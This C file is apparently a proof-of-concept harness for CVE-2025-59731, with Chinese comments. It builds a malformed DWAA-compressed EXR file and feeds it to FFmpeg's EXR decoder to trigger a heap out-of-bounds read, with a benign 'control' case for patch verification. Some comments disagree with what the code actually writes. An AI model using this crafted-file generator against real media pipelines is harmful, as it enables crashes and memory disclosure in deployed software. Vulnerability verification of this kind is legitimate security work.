/*
 * CVE-2025-59731 运行验证 PoC — third_party/ffmpeg exr.c dwa_uncompress
 * RLE raw buffer 越界读（CWE-125）
 *
 * 缺陷：dwa_uncompress 中 rle_raw_size 直接取自输入文件（src+56, AV_RL64），
 * rle() 解码写入 td->rle_raw_data（大小 = rle_raw_size），但后续
 * "if (s->nb_channels < 4) return 0;" 之后的 alpha 重建循环按
 *   ai0 = rle_raw_data + y*xsize
 *   ai1 = rle_raw_data + y*xsize + rle_raw_size/2
 * 读取（y 到 td->ysize、x 到 td->xsize），无
 * "2*xsize*ysize <= rle_raw_size" 约束——攻击者声明小 rle_raw_size
 * （例如 8 字节）+ 大 xsize/ysize，解出 alpha 行指针越过 rle_raw_data
 * 缓冲末尾 → ASan heap-buffer-overflow READ。
 *
 * 上游修复：FFmpeg 0d9c003d7638（n8.0，2025-08-06；cherry-pick 到
 * n7.1.2 为 d7e188f33f63）——补三处：
 *   1) have_rle 标志（本树 1159 行仍用 td->rle_raw_data 非空判断）；
 *   2) (uint64_t)rle_raw_size > INT_MAX 拒绝；
 *   3) 2LL * xsize * ysize > rle_raw_size 拒绝（本修复 3 即本案触发点）。
 * 等价性：OH third_party_ffmpeg（基线 FFmpeg 7.1.1）exr.c 与上游 n7.1.1
 * 同源；上述三个修复特征在树内 exr.c 全部缺失（2026-12-17 实测 grep
 * have_rle/2LL * td->xsize 0 命中）。
 *
 * 触发构造（DWAA 扫描线块，scan_lines_per_block=32）：
 *   - 图像 64x40（xsize=64, ysize=min(32,40)=32），4 通道 HALF（B,G,R,A），
 *     pixel_type=HALF → current_channel_offset=8（4ch×2B，DWA+HALF 再×2）；
 *   - 块内 dwa 头（88B）：version=2；lo/ac/dc/rle 各 size=0、ac_count=0、
 *     dc_count = dc_w*dc_h*3 = 8*4*3 = 96；rle_csize=rle_usize=0、
 *     rle_raw_size=8（畸形小值——正是缺陷输入）；
 *   - rle 三元组 (raw>0, csize>0, usize>0) 需要全正才进 rle 分支；
 *     否则 rle_raw_data 恒 NULL，alpha 循环条件 td->rle_raw_data 不成立，
 *     循环不执行。故 trigger 必须给 rle_csize/usize 正值：本 PoC 用
 *     rle_csize=1、rle_usize=1、rle_raw_size=8，zlib uncompress 由 PoC
 *     预置 1 字节 deflate 流（zlib header + final empty block）满足
 *     dest_len==rle_usize；rle() 以 uncompressed_size=1、
 *     raw_size=8 调用，写入量受 rle() 自身 dsize 约束（≤8），
 *     分配即 8+padding，因此 rle() 本身不越界——越界发生在 alpha 读循环
 *     （需要 xsize*ysize*2 字节却只有 8 字节）。
 *   - dc_count=96 需要 ac/dc zip 数据：dc 段 uncompress(td->dc_data...,
 *     agb.buffer, dc_size)。给 dc_size = 压缩后 96*2=192 字节 zlib 流。
 *     ac_count=0 时跳过 ac 段（ac_size=0 → 不进入 ac if）。
 *
 * 判读：
 *   trigger：ASan heap-buffer-overflow READ（READ of size 1，栈帧
 *     dwa_uncompress alpha 循环，ai0/ai1 越过 rle_raw_data 末尾）；
 *   control：rle_raw_size = 2*xsize*ysize = 4096（合法值），alpha 循环
 *     在界内，解码正常完成（无 ASan 报告）；
 *   补丁版（回移 0d9c003d）：trigger 在 2LL*xsize*ysize > rle_raw_size
 *     处返回 AVERROR_INVALIDDATA，decode_block 报错退出（不崩溃）。
 *
 * 用法：./poc_exr_59731 trigger|control
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

#include <libavcodec/avcodec.h>
#include <libavutil/frame.h>
#include <libavutil/mem.h>

/* zlib 压缩最小流：zlib header(2B) + deflate final empty fixed block(1B) + adler32(4B) */
static const uint8_t Z_EMPTY[] = {
    0x78, 0x9c, 0x03, 0x00, 0x00, 0x00, 0x00, 0x01
};

static void put32(FILE *f, int32_t v) { fwrite(&v, 4, 1, f); }
static void put64(FILE *f, int64_t v) { fwrite(&v, 8, 1, f); }
static void putattr_str(FILE *f, const char *name, const char *type, const char *val)
{
    fputs(name, f); fputc(0, f);
    fputs(type, f); fputc(0, f);
    int32_t n = (int32_t)strlen(val) + 1;
    put32(f, n);
    fwrite(val, 1, n, f);
}

/* channels 属性：chlist，每通道 = name\0 + pixelType(4) + pLinear(4)+reserved(4? 按 16B 定长)
 * OpenEXR chlist 布局：name\0, int pixelType, int pLinear(1B 实际)+ 保留 3B, int xSampling, int ySampling → 除名字外 16 字节
 */
static void put_channel(FILE *f, const char *name, int32_t ptype)
{
    fputs(name, f); fputc(0, f);
    put32(f, ptype);          /* pixel type: 0=UINT 1=HALF 2=FLOAT */
    put32(f, 0);              /* pLinear + reserved */
    put32(f, 1);              /* xSampling */
    put32(f, 1);              /* ySampling */
}

/* 上面直接手搓太容易错。改用一个干净的全缓冲构造器： */
static uint8_t *g_buf;
static size_t g_len, g_cap;
static void bput(const void *p, size_t n)
{
    if (g_len + n > g_cap) {
        g_cap = (g_len + n) * 2 + 1024;
        g_buf = realloc(g_buf, g_cap);
        if (!g_buf) { perror("realloc"); exit(5); }
    }
    memcpy(g_buf + g_len, p, n);
    g_len += n;
}
static void b32(int32_t v) { bput(&v, 4); }
static void b64v(int64_t v) { bput(&v, 8); }
static void bstr(const char *s) { bput(s, strlen(s) + 1); }
static void bbyte(uint8_t c) { bput(&c, 1); }

#include <zlib.h>

static void build_file(const char *path, int w, int h, int64_t rle_raw_size)
{
    g_len = 0;

    b32(20000630);            /* magic */
    bbyte(2); bbyte(0); bbyte(0); bbyte(0); /* version 2, flags 0 */

    /* channels chlist */
    bstr("channels"); bstr("chlist");
    size_t sizeAt = g_len; b32(0);          /* 占位 */
    size_t chBegin = g_len;
    const char *names[4] = { "B", "G", "R", "A" };
    for (int i = 0; i < 4; i++) {
        bstr(names[i]);
        b32(1);  /* pixel type HALF */
        b32(0);  /* pLinear+reserved */
        b32(1);  /* xSampling */
        b32(1);  /* ySampling */
    }
    bbyte(0);
    int32_t chSize = (int32_t)(g_len - chBegin);
    memcpy(g_buf + sizeAt, &chSize, 4);

    /* compression = DWAA（enum ExrCompr 第 9 项，0 起 → 值 8） */
    bstr("compression"); bstr("compression"); b32(1); bbyte(8);

    /* dataWindow / displayWindow */
    bstr("dataWindow"); bstr("box2i"); b32(16);
    b32(0); b32(0); b32(w - 1); b32(h - 1);
    bstr("displayWindow"); bstr("box2i"); b32(16);
    b32(0); b32(0); b32(w - 1); b32(h - 1);

    /* lineOrder */
    bstr("lineOrder"); bstr("lineOrder"); b32(1); bbyte(0);
    /* pixelAspectRatio */
    bstr("pixelAspectRatio"); bstr("float"); b32(4); b32(0x3f800000);

    bbyte(0);                  /* header end */

    /* 块 0 offset */
    size_t offAt = g_len;
    b64v(0);                   /* 占位 */

    size_t chunkAt = g_len;
    b32(0);                    /* y = 0 */
    size_t dsAt = g_len;
    b32(0);                    /* data_size 占位 */

    size_t dwaAt = g_len;
    b64v(2);                   /* version */
    b64v(0);                   /* lo_usize */
    b64v(0);                   /* lo_size */
    b64v(0);                   /* ac_size */
    size_t dcSizeAt = g_len;
    b64v(0);                   /* dc_size 占位 */
    b64v(1);                   /* rle_csize = 1 */
    b64v(2);                   /* rle_usize 占位（回填实际值） */
    b64v(rle_raw_size);        /* rle_raw_size */
    b64v(0);                   /* ac_count */
    b64v(96);                  /* dc_count = 8*4*3（64x32 → dc_w=8,dc_h=4）*/
    b64v(0);                   /* ac_compression */

    bbyte(2); bbyte(0);        /* skip = 2 */

    /* dc 段（在 rle 段之前被消费）：zlib 压 192B 零 */
    {
        uint8_t plain[192];
        memset(plain, 0, sizeof(plain));
        uint8_t comp[256];
        uLongf clen = sizeof(comp);
        if (compress2(comp, &clen, plain, sizeof(plain), 6) != Z_OK) exit(4);
        bput(comp, clen);
        int64_t dcs = (int64_t)clen;
        memcpy(g_buf + dcSizeAt, &dcs, 8);
    }
    /* rle 段：1 字节。zlib 空流首字节 0x78 —— uncompress(dest_len=1) 会
     * 解出 0 字节并 Z_OK? 空流输出 0 字节，dest_len(1) != rle_usize(1)?
     * 实际要求 dest_len == rle_usize。用 1 字节 deflate 流输出 1 字节：
     * 手搓 stored block：zlib hdr + final stored, len=1, nlen, data, adler。
     * 简单起见压 1 个 0 字节。 */
    size_t rleCsizeFieldAt = dwaAt + 5 * 8;   /* rle_csize 字段位置（第 6 个 int64） */
    {
        /* rle() 要求写满 uncompressed_size=rle_raw_size：
         * repeat 码（count>=0）写 count+1 次、耗 2 字节；
         * literal 码（count<0）拷 -count 字节、耗 1+(-count) 字节。
         * trigger raw=8：源 2 字节 {0x07,0x00} → repeat 8 字节 0，恰好写满。
         * control raw=4096：4096 = 32×128 → 32 对 (0x7F,0x00)，源 64 字节。 */
        uint8_t plain[80];
        size_t n = 0;
        if (rle_raw_size == 8) {
            plain[n++] = 0x07; plain[n++] = 0x00;
        } else {
            for (int i = 0; i < 32; i++) { plain[n++] = 0x7F; plain[n++] = 0x00; }
        }
        uint8_t comp[128];
        uLongf clen = sizeof(comp);
        if (compress2(comp, &clen, plain, n, 6) != Z_OK) exit(4);
        bput(comp, clen);
        /* rle_usize = 解压后字节数 n（也要回填：n=2 或 66） */
        int64_t rus = (int64_t)n;
        memcpy(g_buf + dwaAt + 6 * 8, &rus, 8);
        int64_t rcs = (int64_t)clen;
        memcpy(g_buf + rleCsizeFieldAt, &rcs, 8);
    }
    /* rle_usize=1 已写。rle() 期望 td->rle_data（rle_usize 字节）解压
     * dest_len==1 ✓；rle(dst=rle_raw_data, src=rle_data, comp=1,
     * uncomp=1)：raw_size 参数是 rle_raw_size —— rle() 内部 dsize=1，
     * 只写 1 字节，安全。 */

    /* 回填 data_size */
    int32_t dsz = (int32_t)(g_len - chunkAt - 8);
    memcpy(g_buf + dsAt, &dsz, 4);
    /* 回填 offset table */
    int64_t off = (int64_t)chunkAt;
    memcpy(g_buf + offAt, &off, 8);

    FILE *f = fopen(path, "wb");
    if (!f) { perror("fopen"); exit(3); }
    fwrite(g_buf, 1, g_len, f);
    fclose(f);
}

int main(int argc, char **argv)
{
    av_log_set_level(AV_LOG_TRACE);

    if (argc != 2 || (strcmp(argv[1], "trigger") && strcmp(argv[1], "control"))) {
        fprintf(stderr, "usage: %s trigger|control\n", argv[0]);
        return 2;
    }
    int control = !strcmp(argv[1], "control");

    /* 64x40：DWAA 块高 32 → ysize=32；xsize=64。
     * alpha 循环需要 2*64*32 = 4096 字节 rle_raw_data。 */
    const char *path = control ? "/tmp/exr59731_control.exr" : "/tmp/exr59731_trigger.exr";
    build_file(path, 64, 40, control ? 4096 : 8);
    printf("case=exr59731_%s file=%s written (%zu bytes)\n", argv[1], path, g_len);

    const AVCodec *codec = avcodec_find_decoder(AV_CODEC_ID_EXR);
    if (!codec) { fprintf(stderr, "exr decoder not built\n"); return 4; }
    AVCodecContext *ctx = avcodec_alloc_context3(codec);
    if (!ctx) return 5;
    if (avcodec_open2(ctx, codec, NULL) < 0) return 6;

    /* 读文件进 packet */
    FILE *f = fopen(path, "rb");
    if (!f) return 7;
    fseek(f, 0, SEEK_END);
    long sz = ftell(f);
    fseek(f, 0, SEEK_SET);
    uint8_t *data = av_malloc(sz + AV_INPUT_BUFFER_PADDING_SIZE);
    memset(data + sz, 0, AV_INPUT_BUFFER_PADDING_SIZE);
    if (fread(data, 1, sz, f) != (size_t)sz) return 8;
    fclose(f);

    AVPacket *pkt = av_packet_alloc();
    pkt->data = data;
    pkt->size = (int)sz;
    int ret = avcodec_send_packet(ctx, pkt);
    printf("case=exr59731_%s send_packet=%d\n", argv[1], ret);

    AVFrame *frame = av_frame_alloc();
    while (avcodec_receive_frame(ctx, frame) >= 0) {
        printf("case=exr59731_%s decoded frame %dx%d fmt=%d\n",
               argv[1], frame->width, frame->height, frame->format);
        av_frame_unref(frame);
    }
    av_frame_free(&frame);
    av_packet_free(&pkt);
    avcodec_free_context(&ctx);
    av_free(data);
    printf("case=exr59731_%s done\n", argv[1]);
    return 0;
}
